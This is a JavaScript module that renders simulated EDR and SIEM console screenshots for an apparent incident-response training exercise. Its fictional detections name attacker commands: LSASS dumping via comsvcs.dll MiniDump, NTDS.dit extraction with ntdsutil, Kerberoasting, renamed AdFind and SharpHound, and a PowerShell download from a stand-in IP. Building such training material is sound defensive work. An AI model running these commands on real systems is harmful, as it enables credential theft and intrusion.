'use strict';
// "Prints" simulados de consoles (EDR, SIEM) em SVG. Estilo genérico, sem marcas ou logotipos reais.
const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const SEV = { Critical: '#b91c1c', High: '#ea580c', Medium: '#ca8a04', Low: '#2563eb', Info: '#475569' };

const T = (x, y, s, o = {}) => `<text x="${x}" y="${y}" fill="${o.fill || '#d8e0f0'}" font-size="${o.size || 13}"${o.bold ? ' font-weight="700"' : ''}${o.mono ? ' font-family="Consolas,Menlo,monospace"' : ''}${o.anchor ? ` text-anchor="${o.anchor}"` : ''}>${esc(s)}</text>`;
const R = (x, y, w, h, fill, o = {}) => `<rect x="${x}" y="${y}" width="${w}" height="${h}" rx="${o.rx ?? 4}" fill="${fill}"${o.stroke ? ` stroke="${o.stroke}" stroke-width="${o.sw || 1.5}"` : ''}/>`;
const clip = (s, n) => (String(s).length > n ? String(s).slice(0, n - 1) + '…' : String(s));
const wrap = (w, h, title, crumb, body) => `<svg xmlns="http://www.w3.org/2000/svg" width="${w}" height="${h}" viewBox="0 0 ${w} ${h}" font-family="Segoe UI,Arial,sans-serif" font-size="13">
<rect width="100%" height="100%" fill="#0f1623"/>${R(0, 0, w, 44, '#18233a', { rx: 0 })}${T(16, 28, title, { bold: true, size: 15 })}${T(w - 16, 28, crumb, { fill: '#8b9bbd', anchor: 'end', size: 12 })}${body}
${T(w - 10, h - 8, 'captura simulada — exercício', { fill: '#5b6b8c', size: 10, anchor: 'end' })}</svg>`;

function table(x, y, cols, rows, o = {}) {
  const rh = o.rh || 32; let out = ''; let cx = x;
  out += R(x, y, cols.reduce((a, c) => a + c.w, 0), 30, '#1b2640', { rx: 0 });
  cols.forEach((c) => { out += T(cx + 8, y + 20, c.name.toUpperCase(), { fill: '#8b9bbd', size: 11, bold: true }); cx += c.w; });
  rows.forEach((r, i) => {
    const ry = y + 30 + i * rh; cx = x;
    out += R(x, ry, cols.reduce((a, c) => a + c.w, 0), rh, i % 2 ? '#121b2c' : '#0f1623', { rx: 0 });
    cols.forEach((c, j) => {
      const v = r[j];
      if (v && typeof v === 'object' && v.chip) out += R(cx + 8, ry + 7, 64, 18, SEV[v.chip] || '#475569', { rx: 9 }) + T(cx + 40, ry + 20, v.chip, { size: 11, anchor: 'middle', bold: true });
      else if (v && typeof v === 'object' && v.mag != null) out += R(cx + 8, ry + 11, 80, 10, '#243251') + R(cx + 8, ry + 11, 8 * v.mag, 10, v.mag >= 7 ? '#ef4444' : v.mag >= 5 ? '#f59e0b' : '#3b82f6') + T(cx + 96, ry + 21, String(v.mag), { size: 12 });
      else out += T(cx + 8, ry + 21, clip(v ?? '', Math.floor(c.w / 6.6)), { mono: c.mono, fill: c.fill, size: c.mono ? 12 : 13 });
      cx += c.w;
    });
  });
  return out;
}

function falconDetections() {
  const cols = [{ name: 'Severity', w: 100 }, { name: 'Time (BRT)', w: 130, mono: true }, { name: 'Host', w: 120 }, { name: 'User', w: 100 }, { name: 'Tactic / technique', w: 220 }, { name: 'Description', w: 340 }, { name: 'Status', w: 110 }];
  const rows = [
    [{ chip: 'High' }, 'Nov 5, 22:10:02', 'fs01', 'adm.rcosta', 'Exfiltration / T1567.002', 'Rclone-like cloud sync binary (renamed)', 'New'],
    [{ chip: 'Medium' }, 'Nov 5, 22:09:40', 'fs01', 'SYSTEM', 'Lateral Movement / T1569.002', 'Service created by remote admin tool', 'New'],
    [{ chip: 'High' }, 'Nov 5, 03:41:33', 'dc01', 'adm.rcosta', 'Credential Access / T1003.003', 'NTDS.dit access via ntdsutil IFM', 'New'],
    [{ chip: 'Medium' }, 'Nov 5, 03:20:11', 'dc01', 'adm.rcosta', 'Lateral Movement / T1021.002', 'Admin share logon from unusual workstation', 'New'],
    [{ chip: 'High' }, 'Nov 5, 02:52:28', 'wks-log-0231', 'jsilva', 'Credential Access / T1558.003', 'Kerberoasting: burst of RC4 ticket requests', 'New'],
    [{ chip: 'Medium' }, 'Nov 5, 02:49:07', 'fs01', 'svc_nessus', 'Credential Access / T1003', 'Credential-access heuristics (security agent)', 'False positive'],
    [{ chip: 'Medium' }, 'Nov 5, 02:31:04', 'wks-log-0231', 'jsilva', 'Collection / T1560.001', 'Archive created in unusual path', 'New'],
    [{ chip: 'High' }, 'Nov 5, 02:30:11', 'wks-log-0231', 'jsilva', 'Credential Access / T1003.001', 'LSASS memory dump via comsvcs.dll', 'New'],
    [{ chip: 'Medium' }, 'Nov 5, 02:12:55', 'dc02', 'svc_nessus', 'Credential Access / T1003', 'Credential-access heuristics (security agent)', 'False positive'],
    [{ chip: 'Low' }, 'Nov 5, 01:22:05', 'wks-log-0231', 'jsilva', 'Command and Control / T1219', 'Remote access tool active (AnyDesk)', 'New'],
    [{ chip: 'Info' }, 'Nov 4, 17:40:12', 'wks-fin-0112', 'mfernandes', 'Execution / T1204', 'Potentially unwanted program: uTorrent', 'New'],
    [{ chip: 'High' }, 'Nov 3, 13:58:41', 'jenkins-ci01', 'jenkins', 'Impact / T1496', 'Cryptominer: communicates with mining pool', 'In progress'],
  ];
  return wrap(1180, 500, 'Endpoint detections', 'Últimos 7 dias · Status: todos · 12 de 214 resultados', table(0, 56, cols, rows) + T(16, 480, 'Política do grupo "Logistica": detect-only (prevenção desativada em estações)', { fill: '#fbbf24', size: 12 }));
}

function falconTree() {
  const node = (x, y, name, sub, bad, w = 250) => R(x, y, w, 50, '#17223a', { stroke: bad ? '#ef4444' : '#2a3756', sw: bad ? 2 : 1 }) + T(x + 10, y + 21, name, { bold: true, mono: true, size: 13 }) + T(x + 10, y + 39, clip(sub, 40), { fill: '#8b9bbd', size: 11 });
  const link = (x1, y1, x2, y2) => `<path d="M${x1} ${y1} C${x1 + 30} ${y1} ${x2 - 30} ${y2} ${x2} ${y2}" fill="none" stroke="#3b4a70" stroke-width="1.5"/>`;
  const kids = [['whoami.exe', 'whoami /all', 1], ['nltest.exe', 'nltest /dclist:atlantica.local', 1], ['net.exe', 'net group "Domain Admins" /domain', 1], ['powershell.exe', 'iwr http://192.0.2.45/a.zip …', 1], ['ntupd.exe', 'original: AdFind.exe', 1], ['svchelper.exe', 'original: SharpHound.exe', 1], ['rundll32.exe', 'comsvcs.dll, MiniDump 724 …', 1]];
  let b = '';
  b += node(30, 280, 'userinit.exe', 'sessão RDP-Tcp#4 · 02:19:20', false, 200) + link(230, 305, 270, 305) + node(270, 280, 'rdpclip.exe', 'user: jsilva', false, 190) + link(460, 305, 500, 305) + node(500, 280, 'cmd.exe', '02:23:05 · user: jsilva', true, 190);
  kids.forEach(([n, s, bad], i) => { const y = 66 + i * 72; b += link(690, 305, 740, y + 25) + node(740, y, n, s, bad, 260); });
  b += link(1000, 66 + 3 * 72 + 25, 1040, 90) + R(1040, 66, 220, 50, '#2a1414', { stroke: '#ef4444', sw: 2 }) + T(1050, 87, 'NetworkConnectIP4', { bold: true, mono: true, size: 12 }) + T(1050, 105, '192.0.2.45:80 → :443', { fill: '#fca5a5', size: 12 });
  b += link(1000, 66 + 5 * 72 + 25, 1040, 66 + 5 * 72 + 25) + R(1040, 66 + 5 * 72, 220, 50, '#17223a', { stroke: '#2a3756' }) + T(1050, 66 + 5 * 72 + 21, 'NetworkConnectIP4', { bold: true, mono: true, size: 12 }) + T(1050, 66 + 5 * 72 + 39, '10.20.1.10:389 (3.114 conn.)', { fill: '#8b9bbd', size: 12 });
  b += T(30, 120, 'Host: wks-log-0231 · Detecção: Discovery / Credential Access', { fill: '#8b9bbd' }) + T(30, 140, 'Linha do tempo: 03/11 02:19 a 05/11 02:30', { fill: '#8b9bbd' });
  return wrap(1290, 640, 'Process tree · wks-log-0231', 'Investigate › Event search › Process timeline', b);
}

function falconHost() {
  const kv = (x, y, k, v, fill) => T(x, y, k, { fill: '#8b9bbd', size: 12 }) + T(x, y + 20, v, { fill: fill || '#d8e0f0', size: 15, bold: true });
  let b = R(24, 64, 740, 330, '#151d2e', { stroke: '#2a3756' });
  b += T(44, 96, 'wks-log-0231', { bold: true, size: 22 }) + R(220, 78, 70, 22, '#14532d', { rx: 11 }) + T(255, 94, 'Online', { size: 12, anchor: 'middle', bold: true });
  b += kv(44, 140, 'Local IP', '10.20.30.231') + kv(260, 140, 'OS', 'Windows 11 Pro 23H2') + kv(500, 140, 'Sensor', '7.12 · último contato 12s');
  b += kv(44, 200, 'Domínio', 'ATLANTICA') + kv(260, 200, 'Grupo de host', 'Logistica (detect-only)', '#fbbf24') + kv(500, 200, 'Último usuário', 'rsouza (08:05) / jsilva (RDP)');
  b += kv(44, 260, 'Detecções (7 dias)', '9 (4 High)', '#f87171') + kv(260, 260, 'Contenção de rede', 'Não contido', '#f87171') + kv(500, 260, 'Prevenção', 'Desativada na política');
  b += R(44, 320, 200, 40, '#b91c1c', { rx: 6 }) + T(144, 346, 'Network Contain', { bold: true, anchor: 'middle', size: 14 }) + R(260, 320, 170, 40, '#243251', { rx: 6 }) + T(345, 346, 'Connect to host', { anchor: 'middle' }) + R(446, 320, 200, 40, '#243251', { rx: 6 }) + T(546, 346, 'Hash blocklist…', { anchor: 'middle' });
  b += R(790, 64, 380, 330, '#151d2e', { stroke: '#2a3756' }) + T(810, 96, 'Atividade recente', { bold: true });
  ['02:30 LSASS dump (High)', '02:52 Kerberoasting (High)', '01:22 AnyDesk ativo (Low)', '04/11 01:50 AnyDesk instalado', '03/11 02:25 net group … (Low)', '03/11 02:23 whoami /all (Low)'].forEach((l, i) => { b += T(810, 130 + i * 38, l, { fill: i < 2 ? '#fca5a5' : '#d8e0f0', size: 13 }); });
  return wrap(1200, 420, 'Host management', 'Falcon-like › Hosts › wks-log-0231', b);
}

function qradar() {
  const cols = [{ name: 'ID', w: 70, mono: true }, { name: 'Description', w: 400 }, { name: 'Magnitude', w: 150 }, { name: 'Offense source', w: 230 }, { name: 'Events', w: 80 }, { name: 'Start', w: 120 }, { name: 'Status', w: 150 }];
  const rows = [
    ['1041', 'Large outbound data transfer', { mag: 8 }, '10.20.2.20 → 198.51.100.200', '94', 'Nov 6 00:22', 'Open'],
    ['1046', 'EDR: credential dump (LSASS)', { mag: 7 }, 'wks-log-0231', '1', 'Nov 5 02:30', 'Open'],
    ['1044', 'Admin logon from unusual host', { mag: 6 }, 'adm.rcosta / 10.20.30.231', '2', 'Nov 5 03:20', 'Open'],
    ['1042', 'Large outbound data transfer', { mag: 6 }, '10.20.4.40 → 203.0.113.150', '18', 'Nov 6 01:10', 'Closed (known dest.)'],
    ['1043', 'Kerberos RC4 ticket burst', { mag: 5 }, 'wks-log-0231', '9', 'Nov 5 02:53', 'Open'],
    ['1023', 'VPN geo anomaly', { mag: 4 }, 'jsilva / 198.51.100.77', '14', 'Nov 3 02:16', 'Closed (auto rule)'],
    ['1045', 'Port scan + failed logons', { mag: 3 }, '10.20.9.5 (nessus01)', '11120', 'Nov 5 01:00', 'Closed (whitelist)'],
  ];
  return wrap(1220, 330, 'Offenses · All offenses', 'Include closed: Yes · Intervalo: 03/11 a 06/11', table(0, 56, cols, rows) + T(16, 312, 'Dica: ordenação padrão por magnitude. Offenses fechadas por regra aparecem só com "Include closed".', { fill: '#8b9bbd', size: 12 }));
}

function splunkBars() {
  const data = [['10.20.2.20 → 198.51.100.200', 47.9, '#ef4444'], ['10.20.4.40 → 203.0.113.150', 30.4, '#3b82f6'], ['10.20.5.14 → 203.0.113.50', 2.1, '#3b82f6'], ['10.20.3.30 → 203.0.113.61', 1.6, '#3b82f6'], ['10.20.30.44 → 203.0.113.77', 0.9, '#3b82f6']];
  let b = R(16, 56, 1068, 52, '#0b101b', { stroke: '#2a3756' }) + T(28, 78, 'index=network sourcetype=fgt_traffic earliest=-24h NOT dstip=10.20.0.0/16 | stats sum(sentbyte) as b by srcip dstip', { mono: true, size: 12, fill: '#a5b4d6' }) + T(28, 98, '| eval GB=round(b/1024/1024/1024,1) | sort - GB | head 5', { mono: true, size: 12, fill: '#a5b4d6' });
  data.forEach(([l, v, c], i) => { const y = 140 + i * 56; b += T(24, y + 20, l, { mono: true, size: 12 }) + R(300, y, 700 * v / 50, 30, c, { rx: 3 }) + T(300 + 700 * v / 50 + 8, y + 21, v + ' GB', { size: 13, bold: true }); });
  b += T(24, 440, 'Janela: 05/11 20:00 a 06/11 06:00 · saída de dados por par origem/destino', { fill: '#8b9bbd', size: 12 });
  return wrap(1100, 470, 'Search · Statistics', 'Splunk-like › Search & Reporting', b);
}

function splunkVpn() {
  const cols = [{ name: 'geo', w: 70 }, { name: 'client_ip', w: 170, mono: true }, { name: 'event', w: 150, mono: true }, { name: 'user', w: 130 }, { name: 'count', w: 80 }, { name: 'first_seen', w: 230, mono: true }];
  const rows = [['NL', '198.51.100.77', 'HTTPREQUEST', 'jsilva / —', '21', '2026-11-02 23:41:07'], ['NL', '198.51.100.77', 'TCPCONN', 'jsilva', '2', '2026-11-03 02:19:11'], ['PT', '85.240.17.9', 'LOGIN', 'agomes', '1', '2026-11-03 08:10:44']];
  const b = R(16, 56, 840, 52, '#0b101b', { stroke: '#2a3756' }) + T(28, 78, 'index=netscaler host=ns-gw01 earliest=11/02 latest=11/04 | stats count min(_time) as first_seen by geo client_ip event user', { mono: true, size: 12, fill: '#a5b4d6' }) + T(28, 98, '| where geo!="BR"', { mono: true, size: 12, fill: '#a5b4d6' }) + table(16, 128, cols, rows) + T(16, 280, '3 resultados · sem evento LOGIN para 198.51.100.77', { fill: '#8b9bbd', size: 12 });
  return wrap(880, 310, 'Search · Statistics', 'Splunk-like › NetScaler › acessos fora do Brasil', b);
}

const shots = [
  ['d2-shot-splunk-vpn', 2, 'Splunk (print)', 'Print: acessos de VPN fora do Brasil (NetScaler)', 'clue-b', splunkVpn],
  ['d3-shot-falcon-detections', 3, 'CrowdStrike Falcon (print)', 'Print: console de detecções (05/11)', 'core', falconDetections],
  ['d3-shot-falcon-tree', 3, 'CrowdStrike Falcon (print)', 'Print: árvore de processos de wks-log-0231', 'core', falconTree],
  ['d3-shot-qradar', 3, 'IBM QRadar (print)', 'Print: lista de offenses (03/11 a 06/11)', 'clue-b', qradar],
  ['d3-shot-splunk-egress', 3, 'Splunk (print)', 'Print: maiores volumes de saída de dados', 'core', splunkBars],
  ['d4-shot-falcon-host', 4, 'CrowdStrike Falcon (print)', 'Print: página do host wks-log-0231 (ação de contenção)', 'core', falconHost],
];
module.exports = { helpers: { esc, T, R, clip, wrap, table, SEV }, docs: shots.map(([id, day, source, title, tag, fn]) => ({ id, day, type: 'image', source, title, tag, adminOnly: false, branch: false, body: fn() })) };
